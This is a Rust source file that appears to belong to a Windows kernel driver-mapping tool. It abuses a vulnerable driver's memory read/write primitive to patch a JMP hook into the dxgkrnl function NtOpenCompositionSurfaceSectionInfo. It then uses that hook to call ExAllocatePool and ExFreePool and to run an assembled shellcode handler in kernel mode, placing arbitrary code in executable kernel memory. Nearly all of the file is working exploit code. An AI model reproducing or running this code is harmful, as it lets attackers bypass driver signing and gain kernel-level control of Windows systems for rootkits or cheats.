pub mod cr3;
pub mod module;

use std::arch::global_asm;
use std::ffi::CString;
use std::io::Error;
use libloading::{Library, Symbol};
use ntapi::ntldr::RTL_PROCESS_MODULE_INFORMATION;
use peload_rs::backend::LoaderBackend;
use peload_rs::execute::MfsRegister;
use peload_rs::hashbrown::HashMap;
use peload_rs::memory::MemoryProtect;
use windows_sys::Win32::Foundation::FreeLibrary;
use windows_sys::Win32::System::LibraryLoader::{LoadLibraryExA, DONT_RESOLVE_DLL_REFERENCES, GetModuleFileNameA};
use winkernl_rs::memory::pagewalk::WalkErr;
use winkernl_rs::sys::{NTSTATUS, POOL_TYPE};
use x86_64::{PhysAddr, VirtAddr};
use crate::driver::DeviceDriver;
use crate::DriverMap;
use crate::mapper::module::{get_all_modules, get_modules_with_modules};

pub enum TypeOfRw {
    Physical,
    Virtual,
}

pub enum MapErr<E> {
    InvalidPml4,
    InvalidPdpt,
    InvalidPd,
    InvalidPt,
    ReadError(E),
    WriteError(E),
    GetModule(Error),
    NotFindedCr3,
    ParsePe(goblin::error::Error),
    ReadFile(Error),
    NotFindedExport(String),
    AddressTooFar,
    AllocFailed,
    GetSymbol(String),
    LoadModule(libloading::Error),
    LoadModuleRaw(Error),
    GetFileName(Error),
    NotGoodMode,
}



impl<E> From<WalkErr<E>> for MapErr<E> {
    fn from(w: WalkErr<E>) -> Self {
        match w {
            WalkErr::ReadErr(e) => Self::ReadError(e),
            WalkErr::InvalidPml4(_) => Self::InvalidPml4,
            WalkErr::InvalidPdpt(_) => Self::InvalidPdpt,
            WalkErr::InvalidPde(_) => Self::InvalidPd,
            WalkErr::InvalidPte(_) => Self::InvalidPt,
        }
    }
}

#[derive(Clone, Copy, PartialOrd, PartialEq, Eq, Ord)]
pub enum HookMode {
    OnExAllocPool,
    OnCustomHandler,
    OnFreePool,
}

#[derive(Clone)]
pub struct FuncHook {
    pub victim_func: VirtAddr,
    pub original_bytes: Vec<u8>,
    hook_mod:HookMode,
}

pub struct VulnDriverMap<'a, T: DriverMap> {
    pub driver: &'a DeviceDriver,
    pub mapper: T,
    pub loaded: Vec<RTL_PROCESS_MODULE_INFORMATION>,
    func_hook: Option<FuncHook>,
    ex_alloc_pool: VirtAddr,
    free_pool: VirtAddr,
    custom_handler: VirtAddr,
    _user32: Library,
    win32u: Library,
    cr3: Option<PhysAddr>
}

// pub struct AllocGuard<'a, T: DriverMap> {
//     vuln_driver: &'a mut VulnDriverMap<'a, T>,
//     base: VirtAddr,
// }
//
// impl<'a, T: DriverMap> AllocGuard<'a, T> {
//     fn write(&mut self, buf: &[u8]) -> Result<(), MapErr<T::E>> {
//         self.vuln_driver.vuln_write_memory(self.base, buf)
//     }
//
//     fn read(&mut self, buf: &mut [u8]) -> Result<(), MapErr<T::E>> {
//         self.vuln_driver.vuln_write_memory(self.base, buf)
//     }
// }
// impl<'a, T: DriverMap> Drop for AllocGuard<'a, T> {
//     fn drop(&mut self) {
//         self.vuln_driver.change_hook_mod_on_free_pool().unwrap_or_else(|_|panic!("failed to change hook mode"));
//     }
// }


impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    fn raw_read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), T::E> {
        self.mapper.read_memory(self.driver, addr, buf)
    }

    fn raw_write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), T::E> {
        self.mapper.write_memory(self.driver, addr, buf)
    }

    pub fn vuln_read_memory(&mut self, va: VirtAddr, buf: &mut [u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_read_memory(phys.as_u64(), buf)
            }
            None => self.raw_read_memory(va.as_u64(), buf)
        }.map_err(MapErr::ReadError)
    }


    pub fn vuln_write_memory(&mut self, va: VirtAddr, buf: &[u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_write_memory(phys.as_u64(), buf)
            }
            None => self.raw_write_memory(va.as_u64(), buf)
        }.map_err(MapErr::WriteError)
    }

    pub fn get_func_addr(&self, module: &str, module_path: &str, func_name: &str) -> Result<VirtAddr, MapErr<T::E>> {
        let module = get_modules_with_modules(module, &self.loaded).map_err(MapErr::GetModule)?;
        let file = std::fs::read(module_path).map_err(MapErr::ReadFile)?;
        let pe = goblin::pe::PE::parse(&file).map_err(MapErr::ParsePe)?;
        let exported = pe.exports.iter().find(|e| e.name.map(|p| p == func_name).unwrap_or(false)).ok_or(MapErr::NotFindedExport(func_name.into()))?;
        Ok(VirtAddr::new(exported.rva as u64 + module.ImageBase as u64))
    }

    pub fn change_hook_on(&mut self, target: VirtAddr, hook_mod: HookMode) -> Result<(), MapErr<T::E>> {
        let victim_func;
        let original_bytes;
        if let Some(hook) = self.func_hook.take() {
            if hook.hook_mod == hook_mod {
                self.func_hook = Some(hook);
                return Ok(())
            }
            victim_func = hook.victim_func;
            original_bytes = hook.original_bytes;
        }  else {
            let exported = self.get_func_addr("dxgkrnl.sys", r"C:\Windows\System32\drivers\dxgkrnl.sys", "NtOpenCompositionSurfaceSectionInfo")?;
            let mut orig = vec![0u8; 5];
            self.vuln_read_memory(exported, &mut orig)?;
            victim_func = exported;
            original_bytes = orig;
        }
        let next_insn = victim_func.as_u64() + 5;
        let rel = (target.as_u64() as i64) - (next_insn as i64);
        let rel_32 = i32::try_from(rel).map_err(|_| MapErr::AddressTooFar)?;
        let rel_bytes = rel_32.to_le_bytes();
        let mut new_bytes = [0u8; 5];
        new_bytes[0] = 0xE9;
        new_bytes[1..5].copy_from_slice(&rel_bytes);
        self.vuln_write_memory(victim_func, &new_bytes)?;
        self.func_hook = Some(FuncHook {victim_func, original_bytes, hook_mod});
        Ok(())
    }

    pub fn change_hook_mod_on_ex_allocate_pool(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.ex_alloc_pool, HookMode::OnExAllocPool)
    }

    pub fn change_hook_mod_on_free_pool(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.free_pool, HookMode::OnFreePool)
    }

    pub fn change_hook_mod_on_custom_handler(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.custom_handler, HookMode::OnCustomHandler)
    }

    pub fn init(&mut self) -> Result<(), MapErr<T::E>> {
        self.loaded = get_all_modules().map_err(MapErr::GetModule)?;
        let ex_alloc_pool = self.get_func_addr("ntoskrnl.exe", r"C:\Windows\System32\ntoskrnl.exe", "ExAllocatePool")?;
        let free_pool = self.get_func_addr("ntoskrnl.exe", r"C:\Windows\System32\ntoskrnl.exe", "ExFreePool")?;
        self.ex_alloc_pool = ex_alloc_pool;
        self.free_pool = free_pool;
        unsafe {
            let handler_size = handler_size() as usize;
            let mut handler_bytes = vec![0u8; handler_size];
            copy_handler(handler_bytes.as_mut_ptr());
            let custom_handler = VirtAddr::new(self.raw_allocate_pool(POOL_TYPE::NonPagedPoolExecute, handler_size)?);
            self.vuln_write_memory(custom_handler, &handler_bytes)?;
            self.custom_handler = custom_handler;
        }
        Ok(())
    }

    pub fn raw_allocate_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::OnExAllocPool).unwrap_or(false) {
            self.change_hook_mod_on_ex_allocate_pool()?;
        }
        let sym_name = "NtOpenCompositionSurfaceSectionInfo";
        unsafe {
            let ntopen: Symbol<extern "system" fn(POOL_TYPE, usize) -> u64> = self.win32u.get(sym_name).map_err(|_|MapErr::GetSymbol(sym_name.into()))?;
            let base = ntopen(pool_type, num_bytes);
            if base == 0 {
                return Err(MapErr::AllocFailed);
            }
            Ok(base)
        }
    }

    pub fn free_pool(&mut self, base: u64) -> Result<(), MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::OnFreePool).unwrap_or(false) {
            self.change_hook_mod_on_free_pool()?;
        }
        let sym_name = "NtOpenCompositionSurfaceSectionInfo";
        unsafe {
            let ntopen: Symbol<extern "system" fn(u64)> = self.win32u.get(sym_name).map_err(|_|MapErr::GetSymbol(sym_name.into()))?;
            ntopen(base);
        }
        Ok(())
    }

    pub fn call_custom_handler(&self, target_jmp: u64) -> Result<i32, MapErr<T::E>> {
        if let Some(func) = &self.func_hook {
            if func.hook_mod != HookMode::OnCustomHandler {
                return Err(MapErr::NotGoodMode);
            }
            let sym_name = "NtOpenCompositionSurfaceSectionInfo";
            unsafe {
                let ntopen: Symbol<extern "system" fn(u64, u64, *const u8) -> NTSTATUS> = self.win32u.get(sym_name).map_err(|_|MapErr::GetSymbol(sym_name.into()))?;
                Ok(ntopen(target_jmp, func.victim_func.as_u64(), func.original_bytes.as_ptr()))
            }
        } else {
            Err(MapErr::NotGoodMode)
        }
    }

    // pub fn allocate_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<AllocGuard<T>, MapErr<T::E>> {
    //     let base = VirtAddr::new(self.raw_allocate_pool(pool_type, num_bytes)?);
    //     Ok(AllocGuard {
    //         base, vuln_driver: self
    //     })
    // }

    pub fn new(mapper: T, driver: &'a DeviceDriver) -> Result<Self, MapErr<T::E>> {
        let user32 = unsafe {Library::new("user32.dll").map_err(MapErr::LoadModule)?};
        let win32u = unsafe {Library::new("win32u.dll").map_err(MapErr::LoadModule)?};
        let mut this = Self {
            driver, mapper,
            cr3: None, loaded: Vec::new(),
            func_hook: None,
            _user32: user32, win32u,
            ex_alloc_pool: VirtAddr::zero(),
            free_pool: VirtAddr::zero(),
            custom_handler: VirtAddr::zero(),
        };
        match T::TYPE_OF_RW {
            TypeOfRw::Virtual => {},
            TypeOfRw::Physical => {
                this.find_system_cr3_low_stub()?;
            },
        }
        this.init()?;
       Ok(this)
    }
}


global_asm!(include_str!("shellcode.asm"));

unsafe extern "C" {
    pub fn handler_size() -> u32;
    pub fn copy_handler(dst: *mut u8);
}

impl<'a, T: DriverMap> Drop for VulnDriverMap<'a, T> {
    fn drop(&mut self) {
        if !self.custom_handler.is_null() {
            self.free_pool(self.custom_handler.as_u64()).unwrap_or_else(|_|panic!("failed to free custom handler"));
        }
        if let Some(hook) = self.func_hook.take() {
            match self.vuln_write_memory(hook.victim_func, &hook.original_bytes) {
                Ok(()) => {},
                Err(_) => panic!("failed to write memory : {:#x} - {:#x?}", hook.victim_func, hook.original_bytes),
            }
        }
    }
}


impl<'a, T: DriverMap> LoaderBackend for VulnDriverMap<'a, T> {
    type E = MapErr<T::E>;
    fn read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), Self::E> {
        self.vuln_read_memory(VirtAddr::new(addr), buf)
    }

    fn write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), Self::E> {
        self.vuln_write_memory(VirtAddr::new(addr), buf)
    }

    fn alloc(&mut self, size: usize, _protect: MemoryProtect) -> Result<u64, Self::E> {
        self.raw_allocate_pool(POOL_TYPE::NonPagedPoolExecute, size)
    }

    fn free(&mut self, addr: u64, _size: usize) -> Result<(), Self::E> {
        self.free_pool(addr)
    }
    fn resolve_sys_path(&mut self, dll_name: &str) -> Result<String, Self::E> {
        let dll_name = CString::new(dll_name).unwrap();
        unsafe {
            let module = LoadLibraryExA(dll_name.as_ptr() as _, std::ptr::null_mut(), DONT_RESOLVE_DLL_REFERENCES);
            if module.is_null() {
                return Err(MapErr::LoadModuleRaw(Error::last_os_error()));
            }

            let mut buffer = vec![0u8; 260];
            let len = GetModuleFileNameA(module, buffer.as_mut_ptr(), buffer.len() as u32);
            let result = if len == 0 {
                Err(MapErr::GetFileName(Error::last_os_error()))
            } else {
                buffer.truncate(len as usize);
                Ok(String::from_utf8_lossy(&buffer).into_owned())
            };
            FreeLibrary(module);
            result
        }
    }

    fn read_file(&mut self, path: &str) -> Result<Vec<u8>, Self::E> {
        std::fs::read(path).map_err(MapErr::ReadFile)
    }

    fn execute(&mut self, addr: u64, _arg: HashMap<MfsRegister, u64>) -> Result<i32, Self::E> {
        self.call_custom_handler(addr)
    }
}